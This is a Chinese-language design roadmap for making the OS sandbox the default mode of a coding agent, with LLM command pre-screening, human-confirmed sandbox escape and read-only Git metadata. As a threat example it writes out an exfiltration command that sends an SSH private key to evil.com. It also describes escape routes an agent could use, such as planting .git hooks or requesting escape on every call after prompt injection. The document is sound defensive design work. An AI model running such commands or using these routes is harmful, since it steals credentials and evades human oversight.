# Sandbox 转日常默认模式 —— 演进规划（草案）

> 创建 2026-07-07 · 最后修改 2026-08-15

> 状态：**主体已落地**——§5.1 / §5.2 是实施进度记录，§6 #5（SDK/headless 默认、跨主机
> resume）是唯一仍待办项，§7 是明确不做项及其触发条件。本文档保留当时的方向推导与取舍，
> 不是当前行为的权威：具体行为以代码与 `doc/v2_architecture.md` § Bash sandbox 为准。
>
> 命名提示：正文写于四档审批时期，`fs_auto` 与 `fs_auto_safety` 后来合并为 `auto_edits`
> （`austere/core/tools/flow/policy/set.py`），按旧名检索代码会一无所获。

## 1. 背景与目标

历史基线 `--tool-mode` 默认 `host`，`sandbox` 是可选的强隔离模式。产品方向变更：
**sandbox 转为 Linux / macOS 上的日常默认模式**（Windows 无 OS 沙箱后端，维持 host）。
CLI 侧已落地这一翻默认（隐式默认 sandbox、无后端降级 host，见 §5.1 阶段4）；SDK/headless
默认仍 `host`。

这个前提翻转会改变一系列此前"可选强隔离"定位下成立的裁决。核心连锁：

- 日常默认模式 = 用户每天的开发流（`pip install` / `npm install` / `git clone|push` /
  `curl` API / 跑测试 / build）都在沙箱里跑 → **纯禁网直接让默认模式开箱不可用**。
- 默认模式必须在真实环境都能起来，尤其容器（CI / devcontainer / K8s）→ bwrap 在这些
  环境失败率高。**当前答案：容器里 bwrap 起不来就回落 `--tool-mode host`**（Landlock
  降级已移出活跃计划、接缝就绪，见 §7），不追求默认模式在所有容器开箱即用。
- 审批模型确认走**混合模式**（见 §3）→ 沙箱成为主防线，LLM 从唯一防线退居只
  裁决出界请求。

### 1.1 设计优先级（严格偏序，本次 review 确立）

sandbox + LLM 审批的目的是三件事：**减少用户审批、增加 Agent 自主运行时间、尽量
提供安全**。但这三件事之上有一条压倒性的第一要义，构成严格偏序（不是并列）：

```text
能完成任务（尤其 bug repro / fix / refactor / debug）   ← 硬约束，不可让步
  └─ 在此前提下：减少审批 + 增加自主运行
       └─ 在此前提下：尽量安全（best-effort 软边界，非可证明边界）
```

推论（贯穿全文）：

- **凡"为安全牺牲能力"的选项一律出局**：禁网、deny-by-default 文件系统、强制 proxy
  都因砸能力而不做或后置。
- **安全是 best-effort**，不假装可证明：全盘可读的"读取即泄露"、网络软边界都是已知
  残留，文档诚实标注而非硬堵。
- **减少审批的主杠杆是"把沙箱边界修宽"**（让命令根本碰不到边界），审批逻辑只处理
  残余出界，是第二位的（见 §3.2）。

## 2. 现状基线（已完成）

现状沙箱 = **文件系统写入隔离 + 命令审批，网络不隔离**。

- OS 沙箱后端：macOS Seatbelt（`sandbox-exec` + 生成 SBPL），Linux bubblewrap。
  全盘可读、写限 workspace 根 + 每次调用 runtime 目录 + `/tmp`（大量程序硬编码
  `/tmp` 不走 TMPDIR，放开写以保日常可用；与全盘可读同级的隔离让步）。
- **网络不隔离**（关键决策，见下）：Seatbelt 用 `(allow default)` 不加 network 规则；
  bwrap 不用 `--unshare-net`，共享宿主网络栈。宿主 127.0.0.1 服务与外部主机都可达。
- 后端探测走真实 `wrap_command` 输出（探测与执行路径不分叉）。
- fail-closed：无可用后端时 `configure(mode="sandbox")` 报错；`bash()` 入口兜底
  拒绝无后端的沙箱执行。
- filesystem 工具 sandbox 与 host 统一为 workspace 作用域。
- 扩展接缝：`SandboxBackend`（`available`/`wrap_command`/`preexec`）+
  `SandboxSpec`（`writable_roots`；网络字段留待后续、见 §7）+ 平台条件化 `_BACKEND_ORDER`。

### 为什么基线不隔离网络（决策记录）

coding agent 必须能访问宿主上已运行的 127.0.0.1 服务（dev server、DB、mock、代理）
来调试——这是基本功能，优先级高于"禁外部网络"。而"禁外部 + 宿主 loopback 可达"在
Linux 上没有廉价实现：

- macOS Seatbelt 按地址过滤、共享宿主网络栈，能精确表达"仅 loopback"——但那是它
  独有的能力。
- Linux `--unshare-net` 建**独立 netns**，loopback 被隔进沙箱自己的 netns，够不到
  宿主服务（也够不到另一个沙箱进程/后台命令的 loopback）。bwrap 的 `loopback_setup()`
  只在该 netns 内拉起 `lo`，不解决跨 netns 问题。
- seccomp-BPF **读不了 `connect` 的 `sockaddr` 指针内容**，无法按 IP 区分 loopback/
  外部；Landlock（ABI≥4）只能限**端口**不能限 IP。所以 Linux 想"宿主 loopback 可达 +
  禁外部"只能上 veth+NAT+防火墙或用户态代理——都是独立网络子系统级别（见 §7）。

因此基线决定：**两平台都不隔离网络**（Linux 去 `--unshare-net`，macOS 去
`deny network*`），网络隔离作为完整能力是独立子系统、威胁模型门控（见 §7）。附带简化：
移除了 bwrap 的 `/run` `/var/run` tmpfs 遮蔽（那是为 `--unshare-net` 防 unix-socket
绕过配套的）、Seatbelt 的 loopback 拆分规则、以及沙箱 env 对 `SSH_AUTH_SOCK`/`DISPLAY`
的剥离（理由是防禁网绕过，已不成立；且 agent 需要 ssh-agent 做 git push）。

**代价**：现状沙箱在网络维度是透明的（能联外网、能连宿主任何 loopback 服务，含
localhost 代理）。与 host 模式一致，靠命令审批兜底——命令预筛的网络轴（§3.3）即标准
best-effort 答案，full allowlist 归 §7 威胁模型门控。

**基线足以支撑"可选强隔离"定位。** 转"日常默认模式"原列三处差距（网络、容器可用性、
审批体验），本次 review 按"能力第一 + best-effort 安全"**重定门槛：只有审批体验（P0 /
P0.5）是真阻塞项**；网络按命令预筛软判（§3.3）、容器按回落 `--tool-mode host`（见 §7）
均以 best-effort / fallback 接受，不再作为切默认的前置。

## 3. 目标形态：混合审批 + 默认沙箱

审批模型确定为 **混合模式（沙箱内自动 + 出界才审批）**，"出界"的实现路径本次
review 定为 **C（沙箱内先跑 → 因越界失败 → LLM 裁决是否放宽重跑并弹审批）**，
理由见 §4 P0。

- 沙箱内命令**免审批自动跑**——把 OS 沙箱从"限制爆炸半径的可选层"升级为"免打断
  自动执行的主边界"，LLM 从唯一防线退居只裁决出界请求。
- 只有**出界**操作（写 workspace 外、疑似外泄的网络）才触发 LLM 裁决 / 人工审批。
- 与 LLM 安全审查那一版计划的设想一致：接入沙箱后 `auto_edits` **演进为**
  沙箱内自动 + LLM 仅裁决出界请求（倾向演进现档而非新造 `ApprovalMode`）。

### 3.1 现状 vs 目标：一次关系倒转

今天 `fs_auto_safety` 对 shell 命令（`RUNS_CODE`/`EXECUTION`）的真相是：
`should_auto_approve` **不放行**它们（只放行 `READS_FS`/`WRITES_FS`），命令走
`CommandSafetyReviewer` 的 LLM 三档裁决——**LLM 在没有任何 OS 隔离的 host 模式下当
shell 的主防线**（phase3 已承认这是软边界，是在补沙箱的缺）。混合模式把这个关系
倒过来：

| | 现在 `fs_auto_safety` | 目标混合模式（`--tool-mode sandbox`） |
|---|---|---|
| 谁兜底 | LLM 裁 safe/dangerous | OS 沙箱物理隔离 |
| 沙箱内命令 | 仍逐条 LLM 审查 | **免审批直接跑** |
| LLM 角色 | 唯一防线 | 只裁决出界请求 |
| 触发人工 | LLM 说 uncertain/dangerous | 只有出界才弹 |

### 3.2 减少审批的主杠杆：把边界修宽，而非把审批做聪明

在"能力第一 + 少审批"下，真正的杠杆不是审批逻辑多聪明，而是**让绝大多数命令根本
碰不到边界**——审批逻辑（C）只处理残余的少数出界。

现状沙箱把**写热点** env（`XDG_CACHE_HOME`/`TMPDIR`）重定向进每次调用的 runtime
dir，让缓存/临时写落在沙箱内、不碰边界、天然免审批。

> **修正（读真实/写沙箱）**：初版把 `HOME`/`XDG_CONFIG_HOME`/`XDG_DATA_HOME` 也一并
> 重定向进 runtime dir 的空临时目录，副作用是工具**读不到真实配置**——`git` 读不到
> `user.name/email`（无 local config 时 `git commit` 直接失败）、`rustup` 找不到默认
> toolchain（`cargo --version` 都报错）、`npm`/`pip` 读不到真实 registry/凭据。因沙箱
> **本就全盘可读**，真实配置本可读，只是 HOME 被指向了空目录。故改为 `HOME` 保持真实
> （`XDG_CONFIG_HOME`/`XDG_DATA_HOME` 同）——工具读真实配置/身份，OS 沙箱仍**拒绝**对
> 真实 HOME 的写（需写 `~` 的重操作如 `cargo` 拉 crate、`rustup` 装 toolchain 会失败，
> 走 `sandbox=false`/host）；只有写热点 cache/tmp 落 runtime dir。此改动不新增读泄露面
> （读本就不隔离）、不动任何写边界。实测：`git` 身份、`cargo --version`、`rustup
> default` 均读通，写 `~/.cache` 仍 `Operation not permitted`。

因此 P0 的第一优先动作是**审计真实 coding session，把常被合法写到的路径尽量纳入
writable 集**（编译缓存、语言工具 state 目录等），把出界率压到最低。出界率越低 →
C 的 LLM 裁决触发越少 → 审批越少。

### 3.3 目标裁决：按"文件 / 命令 / 网络"三轴分治（`--tool-mode sandbox`，方案 b）

沙箱物理隔离只兜住一根轴（越界写）；命令**本体的破坏**（`rm -rf` 界内、`git reset
--hard`…）与**联网离机**沙箱都兜不住——workspace 故意可写、网络透明。所以按"谁能兜"
切三轴，这就是**方案 b：文件靠沙箱物理兜；命令/网络靠一道 LLM 命令预筛软兜 + 硬红线 +
git 兜底**：

```text
文件轴（沙箱物理兜底 → 出界升级闸，失败后审）:
  · 写 workspace / 缓存内   → 直接跑，免审              ← 绝大多数命中这里
  · 因越界写失败           → LLM 裁决:
       常规越界/安全       → 弹一次"放宽重跑"审批（合法 repro/install 继续）
       疑似危险            → danger 人工审批，默认 cancel
       裁决不可用          → fail-closed 转人工

命令轴 + 网络轴（沙箱兜不住命令本体 → 硬红线 + 一道命令预筛，跑前审）:
  · 硬红线（blocklist + rm-target：不可逆宿主破坏/逃逸/删 workspace 根/通配删）
      → 无条件拒绝（保守维持窄）
  · 命令预筛（一次 LLM 调用，同时判两类沙箱管不了的残余危害）:
      命令轴 = 界内大规模/不可逆破坏（git reset --hard、git clean -fdx、rm -rf 多路径…）
      网络轴 = 离机/外泄（curl 外传本地文件、git push 陌生 remote、包发布…）
  · 无可疑              → 免审直接跑（日常删单文件、常规 install/push 照过）
  · 疑似破坏/外泄       → danger 人工审批，默认 cancel
  · 预筛不可用          → fail-closed 转人工
```

**命令轴为什么是保守版**：agent 必须能删文件、reset、clean 作为正常工作（rebase、
重构、清构建产物），把所有界内破坏转审批会造成审批洪水、违反"减少审批"。所以命令轴
**主兜底是 git + checkpoint，不是审批**；硬红线维持窄，命令预筛只 flag **明显大规模 /
改历史 / 不可逆**的操作，日常删单文件照过。

**残留（必须诚实标注）**：bash 的文件改动是 "unknown side effects"，**`/rollback`
撤不了**（只有 first-party `write_file`/`update_file` 可逆）。所以界内破坏的真兜底是
**git**——未提交工作被 bash 毁掉就是没了。与"全盘可读"同属 best-effort 残留。

**网络轴为什么保留预筛（而非沙箱内彻底免审）**：沙箱只物理隔离文件写入，网络透明
（外部网络收回不进活跃计划、威胁模型门控，见 §7）。若沙箱内彻底免审，`curl evil.com -d
@~/.ssh/id_rsa` 这类不越界写、只联网外传的命令会自动跑——反而比 host 的 `fs_auto_safety`
更松。所以命令预筛的网络维度是这里的**标准 best-effort 答案**（要可证明的外泄边界见 §7）。

**成本**：命令预筛是一次 LLM 调用（非审批，不打断用户），只有判为可疑才升级人工。是否
用廉价启发式（命令含 `rm -rf`/`git reset`/`curl`/`git push`/…）先过滤、只对疑似命令跑
预筛，是实现层选择（见 §6 仍需拍板）。

> 注：容器可用性仍是"日常默认模式"的现实约束（沙箱起不来就回落 `--tool-mode host`，
> Landlock 降级已移出活跃计划、见 §7）；
> 但**外部网络收回（allowlist）在能力第一下不进活跃计划**——默认拦 pypi/npm/github/
> git-push 会砸能力，其安全收益只是 best-effort 级；命令预筛的网络轴即标准答案，full
> allowlist 威胁模型门控、见 §7。

### 3.4 host 模式下的 fs_auto_safety（预执行闸，不变）

`fs_auto_safety` 是 `ApprovalMode`，与 `--tool-mode` **正交**——§3.1–3.3 讲的都是
`sandbox` 那一格。host 那一格**保持 phase3 现状不变**：host 没有沙箱当主防线，LLM
安全审查就是**唯一的自动闸门**，每条走到 `REQUIRE_APPROVAL` 的执行命令都过一次预执行
三档裁决（`safe` 一次性放行 / `uncertain`/`dangerous` 转人工）。仍是软边界。

两个维度的组合：

| approval_mode \ tool_mode | **host** | **sandbox** |
|---|---|---|
| manual | 逐条人工 | 逐条人工 |
| fs_auto | fs 自动，命令人工 | fs 自动，命令人工 |
| **fs_auto_safety** | **LLM 预执行闸（不变）** | **文件沙箱兜 + 命令预筛（破坏/外泄，§3.3 方案 b）** |
| auto | 全自动 | 全自动 |

**同一个 `fs_auto_safety`，两格是两种审查语义**：

- **host = 预执行闸（pre-exec gate）**：无任何物理容器，LLM 必须在命令**跑之前**判
  "能不能跑"，每条 risky 命令都过。
- **sandbox = 文件的出界升级闸（失败后审）+ 命令预筛（破坏/外泄，跑前审）**：文件靠
  沙箱物理兜、只在越界失败后裁升级；命令本体的界内破坏与联网离机靠命令预筛兜（方案 b）。
  绝大多数命令的文件维度到不了 LLM。

实现上，今天 `_should_safety_review`（`executor.py`）**不看 tool-mode**，两格行为
一样（都跑全维度预执行审查）。落地即是**给它引入 tool-mode 分支**：host 保持现状，
sandbox 改成"文件不预审 + 命令预筛（破坏/外泄）"。

### 3.5 沙箱逃逸（主动 host 请求，per-call）

有些命令确实需要写 workspace 外、装全局工具或改动用户/系统状态，无法在沙箱边界内完成。
这是**混合 session**的刚需——默认沙箱、但个别命令要 host。§3.3 的 path C 是**反应式**
逃逸（撞沙箱失败后 escalate）；这里补的是**主动式**逃逸（需求本身已能证明必须使用 host，
不必先撞墙）。两者**共用同一条"放宽 / host 重跑 + 审批"通道**，只是触发不同。

**形态（本次 review 定为 per-call，不做持久化 allowlist）**：

- `bash` 加一个可选逃逸信号（如 `sandbox=false` / `escalate_reason`）。仅当完成用户请求确实
  需要 host 访问且不存在沙箱内替代方案时，agent 才可用它发起审批；不得为图方便、绕过未解释
  的失败或替代可行的沙箱内方案而设置。命中即：
  - 按 **DANGEROUS 风险**处理，danger 框、明示"⚠ 这条将在沙箱**外**以 host 权限运行"；
  - 批准后以 host / 放宽 spec 跑；逃逸本身由工具参数 `sandbox=false` 留痕——journal 原样
    记录调用参数（`ToolInvocationRecord.arguments`），审批与渲染侧由
    `ToolInvocation.execution_sandboxed` 标出"沙箱外"，没有单独的 journal 字段。
- **不做持久化 host-escape allowlist**——只 per-call，一条一授权。

**硬不变量（钉死）**：逃逸 = 主动移除物理隔离，是**唯一不能靠"沙箱兜"的地方**：

- **agent 只能"请求"，人类"确认"**。绝不让 agent 单方面跳出沙箱——否则被绕晕/被注入的
  agent 每条都逃逸，沙箱形同虚设。
- **永不 LLM-safe 自动放行**：`fs_auto_safety` 的命令预筛**不得**把逃逸判成 safe-auto，
  一律落人工。
- **审批遵循 `ApprovalMode`**：manual / fs_auto / fs_auto_safety 下逃逸都走人工（DANGEROUS
  在默认策略即 `REQUIRE_APPROVAL`）；**`auto` 档不强制人工**——用户已全局明示"信任一切"，
  逃逸随 `auto` 自动跑，不为它破例（本次 review 决定）。
- 逃逸命令**跳过沙箱**→ 文件轴物理兜底消失，此时**命令预筛 + 人工审批是仅有的闸**——
  正因如此非 `auto` 档必须人工。

### 3.6 fs 工具的 out-of-scope 审批（与 tool-mode 正交）

§3.1–3.5 讲的都是 **bash/shell**（受 OS 沙箱约束）。**first-party fs 工具**
（`read_file`/`write_file`/`update_file`/…）是另一条路：纯 in-process Python I/O，
**任何模式都不经过 OS 沙箱**（`paths.py`：*"the OS-level sandbox applies to shell
commands only"*）。今天它被 `_resolve()` **硬锁在 workspace**（越界直接 `PermissionError`），
于是出现不一致：bash 能出界（带审批），fs 工具却完全够不到 workspace 外。

**目标规则（两模式完全一致——fs 工具任何模式都不走沙箱，审批是仅有的闸）**：

| fs 操作位置 | 处置 |
|---|---|
| **in-scope**（workspace） | 按现状：fs_auto / fs_auto_safety 自动、manual 逐条 |
| **out-of-scope 写** | **强制人工**（fs_auto / fs_auto_safety 也不自动；`auto` 档随全局，与 §3.5 一致） |
| **out-of-scope 读** | **放行**（保持 `READS_FS`，不加闸——选项 B） |

**为什么 sandbox 模式不特殊处理**：沙箱兜不到 fs 工具（非子进程），所以 out-of-scope 的
fs 写在 sandbox 下审批不是"沙箱之外的第二道"，而是**唯一的一道**。规则因此与 host 一致，
不按 tool-mode 分叉。

**为什么读放行（选项 B）**：bash 的读在两模式下本就全开（host 全环境、sandbox 全盘可读），
只堵 fs 工具的读、agent 仍可 `bash: cat ~/.ssh/...`——安全增益有限却加摩擦。故只堵
out-of-scope **写**，读随 `READS_FS` 放行。

**附带优势**：out-of-scope 写经 fs 工具**可 `/rollback`**（记 before/after hash + 旧字节），
而 bash 越界写是 unknown side effect、不可逆。→ 越界写应引导走 fs 工具，比 bash 更安全。

## 4. 工作项

按优先级排列。每项标注动机、难度、依赖、实现草图、开放问题。

### P0 — 混合审批模型（主线，串起其余各项）

**动机**：默认沙箱模式的价值兑现点。没有它，默认沙箱只是"默认多一层隔离"，
不改变逐命令审批的重体验，也就兑现不了"减少审批 + 增加自主运行"。

**难度**：中高。真正的难点不在"沙箱内自动批准"（那是 `PolicySet` /
`approval_mode` 的扩展），而在**"出界"如何界定与转审批**。

**依赖**：现有 `PolicySet.approval_mode`（`manual`/`fs_auto`/`fs_auto_safety`/`auto`）、
`fs_auto_safety` 的 `CommandSafetyReviewer`、OS 沙箱运行时拦截能力。

**"出界"实现路径：本次 review 定为 C。** shell 命令能写任意路径、连任意地址，
**执行前难以静态判断是否出界**（这正是当初移除 execution workspace path guard 的
原因）。三条候选按 §1.1"能力第一"偏序判决：

- **A. 出界直接失败 + agent 自适应** —— **出局**。违反第一要义：bug repro 常需写
  workspace 外（hardcode 路径的构建、装全局工具、动 `~/.cache`），A 让它们静默失败，
  agent 撞墙自愈 = 能力打折 + 浪费自主运行时间。
- **B. 静态预判 + escalation 工具** —— **出局**。静态分析不可靠，Austere 已因此砍过
  path guard，不重蹈。
- **C. 失败后 LLM 裁决重跑**（类 Claude Code `dangerouslyDisableSandbox`）——
  **选定**。沙箱内先跑，因沙箱拒绝而失败时，LLM 裁决是否以放宽模式重跑并弹审批。
  同时满足三条偏序：能力（合法越界能提权继续，不 dead-end）、少审批（沙箱内全自动）、
  best-effort 安全（LLM 只在边界裁一刀）；且与 `fs_auto_safety` +
  `CommandSafetyReviewer` 现有链路最连续。

**P0 第一优先动作 = 把 writable 集修宽**（见 §3.2）：出界率越低，C 触发越少，审批越少。
审批逻辑是第二位的。

**子问题（C 的成本）**：沙箱要把"因越界失败"与"普通失败（命令本身写错了）"区分开
（退出码 / stderr 特征识别）；识别不到的越界 fail-closed 转人工。

**接线点**：

1. `PolicySet.should_auto_approve` × 命令预筛的**次序**：沙箱内 `RUNS_CODE`/`EXECUTION`
   文件维度可自动，但**必须先过 #4 命令预筛、通过才自动放行**（需把 tool-mode / 沙箱
   是否激活透进 policy 或 invocation——当前 `PolicySet` 不知道）。
2. `shell/sandbox.py` 后端：加"越界失败识别"（区分沙箱 deny 与命令自身报错）。
3. `flow/executor.py`：在 `_invoke_provider` 后接"越界失败 → 复用 `safety_reviewer`
   裁决 → 弹'放宽重跑'审批 → 以放宽 spec 重跑"循环。瞬态 `safety_review` 字段、
   `SAFETY_REVIEWED` 审计事件都现成。
4. `_should_safety_review` + `CommandSafetyReviewer`：sandbox 模式下改为**文件维度
   跳过、只对命令本体残余危害（界内大规模/不可逆破坏 + 网络离机）做预执行命令预筛**
   （方案 b，§3.3 命令预筛）——复用现有审查器、把提示词收窄到"破坏 + 外泄"两类；host
   模式保持全维度预执行审查不变。
5. **沙箱逃逸入口（§3.5，per-call）**：`bash` 加可选逃逸信号；命中即按 DANGEROUS 走审批、
   **复用第 3 点的 host / 放宽 spec 重跑通道**，逃逸以工具参数 `sandbox=false` 留痕。命令预筛
   （第 4 点）不得把逃逸判成 safe-auto；`auto` 档随全局自动，其余档强制人工。

**⚠ 次序坑（#1 ↔ #4，必须先解）**：`executor.py` 现在是"安全审查**只在未 auto-approve
时**才跑"（`pending_safety_review = REQUIRE_APPROVAL and not auto_approved and …`）。若直接
把沙箱内 `RUNS_CODE` 塞进自动集，命令预筛会被**短路跳过**，`curl … -d @~/.ssh/…` 这类只
联网命令自动跑——§3.3 要防的网络外泄洞又开回来。所以必须把次序**反转**：沙箱内 `RUNS_CODE`
先跑命令预筛、判无可疑才 auto-approve，可疑则落人工。这是 executor approve/review 排序的
改动，不是简单往自动集加一个 risk；**`#1` 与 `#4` 必须同批落地**。

**重估 phase3"发布/离机副作用永不 safe"**：该启发式在纯 host 软边界下成立；但"能力
第一"下 `git push`（到仓库自己的 remote）是核心能力，不能永久卡审批。应把"永不 safe"
收窄到**真·外泄**（把本地文件 POST 到陌生域名、`pip publish` 到公共 registry），
git push / 常规 install 不在其列。

### P0.5 — fs 工具 out-of-scope 审批（独立项，与 tool-mode 正交）

**动机**：见 §3.6——补齐"bash 能出界、fs 工具却锁死在 workspace"的不一致；让 agent 能
读/写 workspace 外（读放行、写带审批），且写可回滚。与沙箱 roadmap 正交，可独立先行。

**难度**：低。复用现有风险解析器，几乎不动 policy 核心。

**接线点**：

1. `paths._resolve()`：out-of-scope 不再 `PermissionError`，改为返回路径 + `in_scope=False`
   标记（读写都放行到这一层，scope 判定集中在此，符合"路径校验集中在 `_resolve`"不变量）。
2. fs 工具加 `resolve_risk`：in-scope 读/写 → `READS_FS`/`WRITES_FS`（现状）；**out-of-scope
   写 → 一个 fs_auto 不自动放行的风险档**（`DANGEROUS` 或专用档）；out-of-scope 读 → 仍
   `READS_FS`（选项 B，放行）。
3. `should_auto_approve` 天然生效：out-of-scope 写的高风险档不在自动集 → 落人工；`auto`
   档仍自动（一致于 §3.5）。**不动 policy 核心。**
4. rollback / mutation recorder：`_resolve` 放开后，out-of-scope 写的 mutation 记录 scope 也
   要跟着放开，保持 out-of-scope 写可逆（before/after hash + 旧字节）。

**开放问题**：out-of-scope 写的风险档用现成 `DANGEROUS` 还是新增专用档（语义更准但要铺开
渲染/审计）。

### 旁支 — 全盘可读的"读取即泄露"

**问题**：`--ro-bind / /` / Seatbelt allow-default-read 让 agent 能读 `~/.ssh`、
`~/.aws`、`.env`，再经命令输出喂给 LLM。禁网 + 禁写挡不住"读出来打印"。

**现状**：这是整个"轻量沙箱"流派（含 Claude Code）共同的天花板，文档已诚实标注。

**默认模式下是否收紧**：若要防，需 deny-by-default 文件系统（只暴露必需路径）或
gVisor/VM —— 摩擦大增，与"低摩擦默认模式"冲突。**倾向不收紧，维持文档标注**，
列为已知残留。

## 5. 优先级与阶段建议

优先级按 §1.1 偏序重排：**能力/价值兑现 > 减少审批 > best-effort 安全**。

| 项 | 优先级 | 难度 | 状态 |
|---|---|---|---|
| P0 混合审批 | **主线（价值核心）** | 中高 | 路径 = C（已定）；分步见下 |
| P0.5 fs out-of-scope 审批 | 独立、可先行 | 低 | 规则已定（§3.6，两模式一致） |
| 旁支 全盘可读 | 不做 | — | 维持文档标注（best-effort 残留） |

> 网络 allowlist / Landlock 降级 / seccomp 均已移出活跃计划（威胁模型门控或接缝就绪、见 §7）。

**建议路线**（价值优先）：

1. **P0 第一步**——修宽 writable 集（§3.2）+ 沙箱内 `RUNS_CODE` **经命令预筛后自动**
   （接线点 #1+#4 必须同批，否则开网络外泄洞）。最低成本先把审批量降下来，验证产品手感。
2. **P0.5**——fs 工具 out-of-scope 审批（低成本、独立，可与 P0 第一步并行）。
3. **P0 第二步**——C 的完整"越界失败 → LLM 裁决 → 放宽重跑"循环 + phase3"永不 safe"
   收窄。
4. **翻默认**——P0/P0.5 落地、手感验证后，把 `--tool-mode` 默认从 `host` 改为 `sandbox`
   （Linux/macOS；Windows 维持 host），一并解掉 §6 #5 的跨主机 resume 兼容。这是整份
   "转默认模式"的兑现终点。

> 与初稿的差异：初稿把网络 allowlist 列"第一刚需"并建议先行；本次 review 按"能力第一"把它
> 移出活跃计划（威胁模型门控、见 §7），P0 分两步先行。

### 5.1 实施进度（2026-07-08，commit `2e9b8c55`）

| 路线步 | 状态 | 落地要点 |
|---|---|---|
| 1（P0 第一步） | **已落地**（1a 审计滚动进行） | `ToolExecutor.execution_sandboxed`（取真实 toolset 态：sandbox 且 backend 可用，非 MCP 染色的 effective mode）；`bash`/`shell` 沙箱内命令走**收窄剖面**——本地编辑/测试/构建/锁定依赖重装为 `safe`，装新包 / git 状态变更 / workspace 外及 `/tmp` 删除 / 界内大规模破坏 / 离机外泄为 `uncertain`/`dangerous`；复用 `safe_by_review`，`should_auto_approve` 不动。 |
| 1a（审计修宽 writable 集） | **首轮已修**（滚动进行） | 审计脚本:`scripts/audit_sandbox_writable_set.py`(在真实 wrap+env 下跑代表性命令,列出被拒的写 + 负向不过度放宽 sanity;各平台各跑一次)。**macOS 首轮**:`git`/`cc`/任何 Xcode 工具链 shim 经 `xcrun` 把 `xcrun_db` 缓存硬编码到 `confstr(_CS_DARWIN_USER_TEMP_DIR)`(=`/var/folders/.../T`),**无视 TMPDIR/XDG**,沙箱内一律 `Operation not permitted`。因无 env 可重定向,把 Darwin 用户级 temp/cache(`.../{T,C}`)加进 Seatbelt 可写集(与 `/tmp` 同级容纳,Linux 不受影响);负向实测真实 HOME、`/usr/local`、文件系统根仍拒。**Linux(bwrap)首轮已实测(Ubuntu)**:① `/dev/shm` + `multiprocessing.shared_memory` → **实测可写**(bwrap `--dev /dev` 已提供可写 `/dev/shm`),原"不含它"的分析假设被推翻,**无需修**;② `/var/tmp` → 实测 DENY,与 `/tmp` 同性质(全局共享 scratch、跨重启持久),已加进两 backend 可写集(bwrap 带存在性 guard,无 `/var/tmp` 的容器不因 bind 失败全盘挂;Seatbelt 对称加);③ `XDG_RUNTIME_DIR`(`/run/user/<uid>`)→ 实测 DENY,但**有意保持拒绝**(记为已知残留):它是宿主活跃 session 运行时目录(dbus/systemd/gpg socket),bind 进可写集是安全倒退,env 重定向又有 dbus/keyring/secret-service 副作用,且 coding 命令罕写——留待确有工具实撞再评估 env 重定向。macOS 的 confstr 问题 Linux 无对应物(Linux 走 XDG/TMPDIR/HOME:缓存类 `XDG_CACHE_HOME`/`TMPDIR` 重定向进 runtime dir,配置类 `HOME`/`XDG_CONFIG_HOME`/`XDG_DATA_HOME` 保持真实以供读——见 §3.2 读真实/写沙箱)。可写集现为:workspace + 每调用 runtime dir + `/tmp` + `/var/tmp`(+ macOS Darwin `{T,C}`)。 |
| 2（P0.5） | **已落地** | `_resolve(require_in_scope=False)` + `is_path_in_scope`（失败关闭）；读放行、读写越界经 `resolve_out_of_scope_risk` → `DANGEROUS`（人工；`auto` 仍自动）；越界写 `UNTRACKED`（不记 rollback、不留旧字节、diff-less 结果）；`preflight_write`/`preflight_update` 只校验纯参数，审批前不向模型泄露文件派生内容（相等性 oracle / 失配片段 / 匹配计数），人类仍经 `ToolPreview` 看完整 diff。 |
| 3（P0 第二步） | **部分落地** | per-call `sandbox=false` 逃逸入口已落地（`DANGEROUS`、永不 LLM-safe-auto、真实工具参数非 resolver-only），host 剖面「发布/离机永不 safe」已收窄到真外泄；**反应式逃逸循环（撞沙箱失败 → 裁决 → 放宽重跑）暂缓**——OS 沙箱 deny 的可靠自动识别不成立，故不做启发式，仅保留主动逃逸。 |
| 4（翻默认） | **CLI 已落地（SDK/resume 待办）** | CLI 隐式默认翻为 sandbox（`cli.py:_resolve_tool_mode`）：无 `--tool-mode` flag 时优先 sandbox，无后端降级 host 并打印一条 info（Windows/无后端主机落 host）。**只有隐式默认降级**——显式 `--tool-mode sandbox` 无后端仍 fail-closed 报错（`configure` 兜底，指向 `--tool-mode host`）。SDK/headless 默认仍 `host`，跨主机 resume 未动（见 §6 #5）。 |

### 5.2 Git 元数据只读（2026-07-12）

沙箱内 **工作树可写、Git 管理元数据只读**：可写的 workspace 里 `.git` 若可写，等于给沙箱
留了一条宿主执行逃逸通道（写 `.git/hooks`/`.git/config`，用户下次在宿主跑 git 即执行），
且"界内破坏主兜底是 git + checkpoint"（§3.3）的兜底资产本身可被沙箱内命令摧毁
（`git reset --hard`、改 reflog）。落地：

- **发现（resolve-only，不扫描）**：`implementations/git/metadata.py`（与 fs 风险层共用的
  单一事实源）每次调用解析各 workspace 根的
  `.git`（目录，或 worktree/submodule 指针文件 → `gitdir:` → `commondir`；指针文件先于解析
  被保护，防重指向绕过）；纯 Python、永不 raise。`_sandbox_spec` 填进
  `SandboxSpec.readonly_subpaths`，两 backend 都 deny（Seatbelt subpath-deny 置于 workspace
  allow 之后——SBPL last-match-wins；bwrap `--ro-bind` 置于全部可写 bind 之后）。
- **macOS 结构性兜底**：Seatbelt 对每个 workspace 根（`SandboxSpec.git_protected_roots`，
  **不含 runtime dir**——其重定向 cache 合法承载构建工具的 git clone）额外发任意深度
  `.git` 段 regex deny，覆盖嵌套仓库/新建仓库/TOCTOU；macOS 上沙箱内 `git init`/`clone`
  到 workspace 会失败。**平台差异（已拍板接受）**：bwrap 无模式匹配，Linux 只保护发现出的
  路径——嵌套 vendored repo、同命令内 `git init && …` TOCTOU、沙箱内新建仓库为已知残留。
- **git 读命令不受影响**：status/log/diff 照常；沙箱 env 设 `GIT_OPTIONAL_LOCKS=0`，读命令
  不再尝试机会性 index.lock。`git reset --hard` 先锁 index、锁失败整条命令失败——git 介导的
  工作树破坏被顺带挡住（`git clean` 不写元数据、仍可删未跟踪文件，靠预筛兜）。
- **状态变更路径**：沙箱内 git 写全部 Permission denied → 走 `sandbox=false`（DANGEROUS、
  永不 LLM-safe-auto）或 host 模式，均人工审批（`auto` 档随全局自动，文档化语义）。收窄剖面
  的 "VCS 状态变更永不 safe" 保留为纵深，不加"反正会失败"措辞以免 reviewer 软化。
- **进程内旁路同步封堵**：`write_file`/`update_file` 改绑 `resolve_write_risk`（先委托
  out-of-scope 检查，再对 git 元数据目标升 `DANGEROUS`，两 tool-mode 一致；读工具不升）。
  否则 fs_auto 下 `write_file .git/hooks/pre-commit` 自动批准，OS 层封堵形同虚设。
